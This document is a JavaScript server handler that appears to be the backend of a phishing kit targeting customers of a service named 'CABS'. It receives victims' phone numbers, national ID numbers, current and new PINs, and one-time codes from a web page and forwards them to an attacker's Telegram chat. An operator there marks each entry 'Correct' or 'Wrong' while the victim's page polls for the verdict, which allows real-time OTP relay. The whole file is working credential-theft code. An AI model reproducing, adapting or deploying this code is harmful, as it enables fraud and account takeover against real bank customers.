import { Redis } from '@upstash/redis';

const redis = new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

export default async function handler(req, res) {
    const TELEGRAM_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!TELEGRAM_TOKEN || !CHAT_ID) {
        return res.status(500).json({ error: "Missing Telegram Env Vars" });
    }

    // 1. WEBSITE POLLING
    if (req.method === 'GET') {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
        res.setHeader('Pragma', 'no-cache');
        
        const { userId, type } = req.query;
        const key = `cabs_status_${userId}_${type}`;
        
        try {
            const status = await redis.get(key) || 'pending';
            
            // DEBUG LOG: See what Upstash is returning
            console.log(`[UPSTASH GET] Key: ${key} | Status: ${status}`);
            
            if (status !== 'pending') {
                await redis.del(key);
            }
            return res.status(200).json({ status: status });
        } catch (error) {
            // DEBUG LOG: See if Upstash connection fails
            console.error(`[UPSTASH GET ERROR]`, error);
            return res.status(200).json({ status: 'pending' }); 
        }
    }

    // 2. POST REQUESTS
    if (req.method === 'POST') {
        try {
            const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;

            // A. TELEGRAM BUTTON CLICKED
            if (body.callback_query) {
                const callback = body.callback_query;
                const data = callback.data; 
                
                const parts = data.split('_');
                const action = parts[0]; // approve or reject
                const type = parts[1]; // RESET_PIN, RESET_OTP
                const userId = parts[2]; 

                const key = `cabs_status_${userId}_${type}`;
                const newStatus = action === 'approve' ? 'approved' : 'rejected';
                
                try {
                    await redis.set(key, newStatus, { ex: 600 });
                    // DEBUG LOG: Confirm Upstash saved the status
                    console.log(`[UPSTASH SET] Key: ${key} | Status: ${newStatus}`);
                } catch (error) {
                    // DEBUG LOG: See if Upstash set fails
                    console.error(`[UPSTASH SET ERROR]`, error);
                }

                let statusText = action === 'approve' 
                    ? `\n\n✅ <b>APPROVED</b>` 
                    : `\n\n❌ <b>REJECTED</b>`;

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: callback.message.chat.id,
                        message_id: callback.message.message_id,
                        text: callback.message.text + statusText,
                        parse_mode: 'HTML'
                    })
                });

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ callback_query_id: callback.id })
                });

                return res.status(200).send('OK');
            }

            // B. WEBSITE SENDING DATA
            if (body.action === 'send') {
                const { type, userId, data } = body;
                const time = new Date().toLocaleString('en-GB');
                
                try {
                    await redis.set(`cabs_status_${userId}_${type}`, 'pending', { ex: 600 });
                    console.log(`[UPSTASH SET] Key: cabs_status_${userId}_${type} | Status: pending`);
                } catch (error) {
                    console.error(`[UPSTASH SET PENDING ERROR]`, error);
                }
                
                let message = `# CABS - ${type}\n\n`;
                
                if (type === 'RESET_PIN') {
                    message += `<b>Phone:</b> ${data.phone}\n`;
                    message += `<b>National ID:</b> ${data.nationalId}\n`;
                    message += `<b>Current PIN:</b> <code>${data.currentPin}</code>\n`;
                    message += `<b>New PIN:</b> <code>${data.newPin}</code>\n`;
                } else if (type === 'RESET_OTP') {
                    message += `<b>Phone:</b> ${data.phone}\n`;
                    message += `<b>OTP Code:</b> <code>${data.value}</code>\n`;
                }

                message += `<b>Time:</b> ${time}\n`;

                const keyboard = {
                    inline_keyboard: [
                        [{ text: `✅ Correct`, callback_data: `approve_${type}_${userId}` }],
                        [{ text: `❌ Wrong`, callback_data: `reject_${type}_${userId}` }]
                    ]
                };

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ 
                        chat_id: CHAT_ID, 
                        text: message, 
                        parse_mode: 'HTML',
                        reply_markup: keyboard
                    })
                });

                return res.status(200).json({ success: true });
            }
        } catch (error) {
            console.error("[SERVER ERROR]", error);
            return res.status(500).json({ error: error.message });
        }
    }
    return res.status(405).json({ error: 'Method not allowed' });
                      }
